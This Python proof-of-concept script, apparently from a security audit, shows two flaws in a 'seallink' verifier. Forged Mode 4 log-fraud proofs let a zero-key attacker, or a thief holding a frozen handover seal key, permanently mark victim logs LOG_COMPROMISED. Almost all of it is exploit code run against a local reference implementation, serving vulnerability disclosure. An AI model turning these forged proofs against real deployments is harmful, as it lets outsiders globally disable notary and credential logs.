#!/usr/bin/env python3
"""
PoC 01 (BLOCKER): Zero-Key Global LOG_COMPROMISED Kill-Switch + L2->L1 Handover/Freeze
Bypass in `seallink-log-fraud/1` Mode 4 (`cp_next_raw_hex`).

Demonstrates two live-verified exploits under strict Draft 2020-12 JSON Schema validation
(`require_jsonschema=True`):
  1A. Zero-Key Global Kill-Switch: Any unprivileged attacker with ZERO victim keys mints
      two attacker-owned transactions (a Profile-W funding tx `g_tx` + a `0x14` tx `bad_tx`
      committing to unparseable garbage `b"not-valid-json-at-all"`) and submits a schema-valid
      Mode 4 `seallink-log-fraud/1` omitting `cp_prev` and targeting ANY victim `log_id`.
      `verify_log_fraud()` returns ADMIT and permanently records `LOG_COMPROMISED` for the
      victim log in `FencedJournal`, killing any notary/release/credential log globally.
  1B. L2 -> L1 Handover & `0x0b(role="log_seal", log_id=L2)` Freeze Bypass: When honest L1
      terminates cleanly via handover into L2, and L2's `log_seal` key is compromised and
      properly frozen via `0x0b(role="log_seal", log_id=L2, h_c)`, the thief can still spend
      L2's `log_seal` after `h_c` with garbage `cp_next_raw_hex` and file Mode 4 fraud
      naming `log_id = L1` + `cp_prev = L1_terminal`. Because `seallink_verifier.py:9929`
      only checks `0x0b` for `L1` (None) and `desc_spend_r` (line 9939) accepts ANY `0x14`
      descendant of `L1_terminal:1` (which is L2's chain!), `verify_log_fraud()` returns ADMIT
      and permanently kills honest already-terminated `L1` (and by inheritance all of `L2`).

Citations:
  - schemas/log.schema.json:510-556
  - spec/SPEC-05-contracts-and-credentials.md:205-207
  - tools/seallink_verifier.py:9366, 9913-9954
"""

from __future__ import annotations

import hashlib
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
NOW = 1800000000


def _h(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def _base_chain(tip_height: int = 750200) -> dict:
    tip_hash = _h(f"tip-{tip_height}")
    return {
        "network": "main",
        "genesis": GENESIS,
        "node_reachable": True,
        "in_ibd": False,
        "txindex": True,
        "tip_height": tip_height,
        "best_header_height": tip_height,
        "tip_hash": tip_hash,
        "tip_header_time": NOW - 60,
        "tip_median_time_past": NOW - 300,
        "tip_first_sight": NOW - 30,
        "now": NOW,
        "clock_watermark": NOW - 10,
        "credible_utc_interval": [NOW - 60, NOW + 60],
        "comparison_peers": [{"id": "peer-1", "healthy": True, "height": tip_height, "hash_at_tip": tip_hash}],
        "observation_bracket": {
            "attempts": 1,
            "consistent": True,
            "start": {"hash": tip_hash, "height": tip_height, "now": NOW},
            "end": {"hash": tip_hash, "height": tip_height, "now": NOW},
            "pre_effect_rechecked": True,
        },
        "rebracket_tip": {"hash": tip_hash, "height": tip_height, "header_time": NOW - 60, "first_sight": NOW - 30, "now": NOW},
        "blocks": {tip_hash: tip_height},
        "txs": {},
        "names": {},
        "name_registrations": {},
    }


def _sign_cp(payload: dict, sk: bytes) -> dict:
    pk = sl.xonly_pubkey(sk)
    return {
        "payload": payload,
        "signatures": {
            "policy": {"m": 1, "pks": [pk]},
            "sigs": [{"pk": pk, "sig": sl.schnorr_sign(sl.signing_digest(payload), sk)}],
        },
    }


def _attach_blocks(ch: dict) -> None:
    """Attach deterministic active-chain block_hash to every confirmed tx & name update (D18-M08)."""
    for tid, tx in ch.get("txs", {}).items():
        h = tx.get("confirmed_height")
        if h is not None:
            bh = _h(f"blk-{h}")
            tx["block_hash"] = bh
            ch["blocks"][bh] = h
    for lins in ch.get("name_registrations", {}).values():
        for nh in lins:
            for u in nh.get("updates", []):
                h = u.get("confirmed_height")
                if h is not None:
                    bh = _h(f"blk-{h}")
                    u["block_hash"] = bh
                    ch["blocks"][bh] = h


def _fake_der_sig() -> str:
    # Syntactically valid canonical BIP-66 DER ECDSA signature + SIGHASH_ALL (0x01)
    r_b = b"\x01" * 32
    s_b = b"\x02" * 32
    body = b"\x02\x20" + r_b + b"\x02\x20" + s_b
    return (b"\x30" + bytes([len(body)]) + body + b"\x01").hex()


def poc_1a_zero_key_global_killswitch() -> None:
    print("=== PoC 1A: Zero-Key Global LOG_COMPROMISED Kill-Switch ===")
    victim_log_id = _h("any-victim-notary-or-release-log-on-earth")

    # Attacker generates their own arbitrary key (zero relationship to victim)
    atk_sk = sl.deterministic_privkey("attacker-zero-victim-keys")
    atk_cpk = sl.compressed_pubkey(atk_sk)
    atk_pol = {"kind": "key", "pk": atk_cpk}
    atk_spk = sl.compile_script_policy(atk_pol)[0].hex()
    fake_der_sig = _fake_der_sig()

    f_txid = _h("attacker-funding-tx")
    g_txid = _h("attacker-genesis-utxo-tx")
    bad_txid = _h("attacker-garbage-0x14-tx")
    garbage_bytes = b"not-valid-json-at-all"
    garbage_sha = hashlib.sha256(garbage_bytes).hexdigest()
    opret_bad = sl.encode_opreturn(0x14, garbage_sha).hex()

    ch = _base_chain(750200)
    ch["txs"][f_txid] = {
        "confirmed_height": 750050,
        "in_mempool": False,
        "inputs": [],
        "outputs": {"0": {"script_pubkey_hex": atk_spk, "spent_by_txid": g_txid}},
    }
    ch["txs"][g_txid] = {
        "confirmed_height": 750100,
        "in_mempool": False,
        "inputs": [{"prev_txid": f_txid, "prev_vout": 0, "script_sig_hex": "", "witness": [fake_der_sig, atk_cpk]}],
        "outputs": {"0": {"script_pubkey_hex": atk_spk, "spent_by_txid": bad_txid}},
    }
    ch["txs"][bad_txid] = {
        "confirmed_height": 750150,
        "in_mempool": False,
        "inputs": [{"prev_txid": g_txid, "prev_vout": 0, "script_sig_hex": "", "witness": [fake_der_sig, atk_cpk]}],
        "outputs": {
            "0": {"script_pubkey_hex": opret_bad},
            "1": {"script_pubkey_hex": sl.P2A_SCRIPTPUBKEY.hex()},
        },
        "opreturn_hex": opret_bad,
        "opreturns": [{"script_pubkey_hex": opret_bad, "value_sat": 0}],
    }
    _attach_blocks(ch)

    # Schema-valid Mode 4 fraud proof omitting cp_prev and naming ANY victim log_id!
    fraud = {
        "type": "seallink-log-fraud/1",
        "network": "main",
        "genesis": GENESIS,
        "role": "notary",
        "log_id": victim_log_id,
        "fraud_mode": "invalid_checkpoint_chain",
        "genesis_seal_outpoint": {"txid": g_txid, "vout": 0},
        "cp_next_txid": bad_txid,
        "cp_next_raw_hex": garbage_bytes.hex(),
    }

    j = sv.FencedJournal(_h("journal-1a"), chain_scope=("main", GENESIS))
    v = sv.Tier1Verifier(require_jsonschema=True)
    res = v.verify_log_fraud(fraud, sv.ChainView(ch), journal=j)

    closures = [e["body"] for e in j.entries if e["kind"] == "closure"]
    print(f"  victim_log_id : {victim_log_id}")
    print(f"  verdict       : {res.verdict} (refusal={res.refusal_code})")
    print(f"  journal_closed: {bool(closures)} -> {closures[0]['subject'] if closures else None}")
    assert res.verdict == "ADMIT", f"Expected buggy ADMIT, got {res}"
    assert j.lookup_closure({"subject_kind": "log", "log_id": victim_log_id, "role": "notary"}) is not None
    print("  CONFIRMED: Zero-key attacker permanently marked arbitrary victim log LOG_COMPROMISED!\n")


def poc_1b_l2_handover_and_0x0b_freeze_bypass() -> None:
    print("=== PoC 1B: L2 Handover & 0x0b(role='log_seal', log_id=L2) Freeze Bypass Killing Honest L1 ===")
    iss_own_sk = sl.deterministic_privkey("iss-1b-owner")
    iss_own_pol = {"kind": "key", "pk": sl.compressed_pubkey(iss_own_sk)}
    iss_notary_sk = sl.deterministic_privkey("iss-1b-notary")
    iss_notary_pk = sl.xonly_pubkey(iss_notary_sk)

    l1_seal_sk = sl.deterministic_privkey("l1-1b-seal")
    l1_seal_cpk = sl.compressed_pubkey(l1_seal_sk)
    l1_seal_pol = {"kind": "key", "pk": l1_seal_cpk}
    l1_seal_spk = sl.compile_script_policy(l1_seal_pol)[0].hex()
    l1_sig = _fake_der_sig()

    l2_seal_sk = sl.deterministic_privkey("l2-1b-seal-stolen")
    l2_seal_cpk = sl.compressed_pubkey(l2_seal_sk)
    l2_seal_pol = {"kind": "key", "pk": l2_seal_cpk}
    l2_seal_spk = sl.compile_script_policy(l2_seal_pol)[0].hex()
    l2_sig = _fake_der_sig()

    iss_reg = {"txid": _h("iss-1b-reg"), "vout": 0}
    issuer_pin = {
        "name": "id/honest-notary",
        "registration": iss_reg,
        "owner_policy": iss_own_pol,
        "role_policy": {"m": 1, "pks": [iss_notary_pk]},
    }

    g1_txid = _h("l1-genesis-tx")
    l1_genesis_op = {"txid": g1_txid, "vout": 0}
    l1_id = sl.compute_log_id("main", GENESIS, "notary", "id/honest-notary", iss_reg, l1_genesis_op)

    # Honest L1 terminates cleanly at seq=1 handing over vout 1 to L2's l2_seal_pol!
    cp1_txid = _h("l1-terminal-handover-tx")
    l2_genesis_op = {"txid": cp1_txid, "vout": 1}
    l2_id = sl.compute_log_id("main", GENESIS, "notary", "id/honest-notary", iss_reg, l2_genesis_op, l1_id, sl.SMT_EMPTY_ROOT)

    cp1_payload = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "issuer": issuer_pin,
        "role": "notary",
        "log_id": l1_id,
        "genesis_seal_outpoint": l1_genesis_op,
        "seq": 1,
        "prev_log_outpoint": l1_genesis_op,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "batch_count": 0,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": sl.EMPTY_BATCH_ROOT,
        "terminal": True,
        "handover_next_policy": l2_seal_pol,
        "handover_next_vout": 1,
    }
    cp1_env = _sign_cp(cp1_payload, iss_notary_sk)
    cp1_ca = sl.content_addr(cp1_env)
    opret_cp1 = sl.encode_opreturn(0x14, cp1_ca).hex()

    # Owner detects L2's log_seal key was stolen at height 750090 and broadcasts 0x0b(role="log_seal", log_id=L2, h_c=750090) at 750110!
    upd0_txid = _h("iss-1b-upd0")
    brk_obj = {
        "type": "seallink-credential-break/1",
        "genesis": GENESIS,
        "issuer": {"name": "id/honest-notary", "registration": iss_reg},
        "name_input": {"txid": upd0_txid, "vout": 0},
        "role": "log_seal",
        "log_id": l2_id,
        "h_c": 750090,
    }
    brk_comm = sl.signing_digest(brk_obj).hex()
    opret_0b_l2 = sl.encode_opreturn(0x0B, brk_comm, h_c=750090).hex()

    # Thief spends stolen L2 seal (cp1_txid:1) at height 750120 (AFTER L2 freeze h_c=750090!) with garbage 0x14
    bad_l2_txid = _h("l2-thief-garbage-tx")
    garbage = b"stolen-l2-garbage-payload"
    opret_bad_l2 = sl.encode_opreturn(0x14, hashlib.sha256(garbage).hexdigest()).hex()

    ch = _base_chain(750200)
    # Name history for id/honest-notary: registration at 750000 with notary key + 0x0b(log_seal, L2) at 750110!
    nh = sv.make_name_history(
        "id/honest-notary",
        iss_reg,
        iss_own_pol,
        {"link": {"notary": iss_notary_pk}},
        first_height=749900,
        update_height=750000,
        update_txid=upd0_txid,
        extra_updates=[
            {
                "txid": _h("iss-1b-0b-l2-tx"),
                "confirmed_height": 750110,
                "value": {"link": {"notary": iss_notary_pk}},
                "opreturn_hex": opret_0b_l2,
                "opreturns": [{"script_pubkey_hex": opret_0b_l2, "value_sat": 0}],
            },
        ],
    )
    ch["names"]["id/honest-notary"] = nh
    ch["name_registrations"]["id/honest-notary"] = [nh]
    f1_txid = _h("l1-funding-tx")
    ch["txs"][f1_txid] = {
        "confirmed_height": 750030,
        "in_mempool": False,
        "inputs": [],
        "outputs": {"0": {"script_pubkey_hex": l1_seal_spk, "spent_by_txid": g1_txid}},
    }
    ch["txs"][g1_txid] = {
        "confirmed_height": 750040,
        "in_mempool": False,
        "inputs": [{"prev_txid": f1_txid, "prev_vout": 0, "script_sig_hex": "", "witness": [l1_sig, l1_seal_cpk]}],
        "outputs": {"0": {"script_pubkey_hex": l1_seal_spk, "spent_by_txid": cp1_txid}},
    }
    ch["txs"][cp1_txid] = {
        "confirmed_height": 750050,
        "in_mempool": False,
        "inputs": [{"prev_txid": g1_txid, "prev_vout": 0, "script_sig_hex": "", "witness": [l1_sig, l1_seal_cpk]}],
        "outputs": {
            "0": {"script_pubkey_hex": opret_cp1},
            "1": {"script_pubkey_hex": l2_seal_spk, "spent_by_txid": bad_l2_txid},
        },
        "opreturn_hex": opret_cp1,
        "opreturns": [{"script_pubkey_hex": opret_cp1, "value_sat": 0}],
    }
    ch["txs"][bad_l2_txid] = {
        "confirmed_height": 750120,
        "in_mempool": False,
        "inputs": [{"prev_txid": cp1_txid, "prev_vout": 1, "script_sig_hex": "", "witness": [l2_sig, l2_seal_cpk]}],
        "outputs": {
            "0": {"script_pubkey_hex": opret_bad_l2},
            "1": {"script_pubkey_hex": sl.P2A_SCRIPTPUBKEY.hex()},
        },
        "opreturn_hex": opret_bad_l2,
        "opreturns": [{"script_pubkey_hex": opret_bad_l2, "value_sat": 0}],
    }
    _attach_blocks(ch)

    fraud = {
        "type": "seallink-log-fraud/1",
        "network": "main",
        "genesis": GENESIS,
        "role": "notary",
        "log_id": l1_id,  # Targeting HONEST already-terminated L1!
        "fraud_mode": "invalid_checkpoint_chain",
        "genesis_seal_outpoint": l1_genesis_op,
        "cp_prev": cp1_env,
        "cp_prev_txid": cp1_txid,
        "cp_next_txid": bad_l2_txid,
        "cp_next_raw_hex": garbage.hex(),
    }

    j = sv.FencedJournal(_h("journal-1b"), chain_scope=("main", GENESIS))
    v = sv.Tier1Verifier(require_jsonschema=True)
    # First confirm L2 IS legitimately frozen by 0x0b(role="log_seal", log_id=L2) at h_c=750090
    l2_freeze = v._log_seal_freeze_for_issuer(issuer_pin, l2_id, sv.ChainView(ch), journal=j)
    l1_freeze = v._log_seal_freeze_for_issuer(issuer_pin, l1_id, sv.ChainView(ch), journal=j)
    print(f"  L1 freeze height (honest terminated): {l1_freeze}")
    print(f"  L2 freeze height (stolen & frozen)  : {l2_freeze}")

    res = v.verify_log_fraud(fraud, sv.ChainView(ch), journal=j)
    print(f"  verdict against HONEST L1           : {res.verdict} (refusal={res.refusal_code})")
    assert res.verdict == "ADMIT", f"Expected buggy ADMIT, got {res}"
    assert j.lookup_closure({"subject_kind": "log", "log_id": l1_id, "role": "notary"}) is not None
    print("  CONFIRMED: Thief of frozen L2 seal killed honest already-terminated L1 via Mode 4 cp_next_raw_hex!")


if __name__ == "__main__":
    poc_1a_zero_key_global_killswitch()
    poc_1b_l2_handover_and_0x0b_freeze_bypass()
    print("\nALL PoC 01 CHECKS CONFIRMED.")
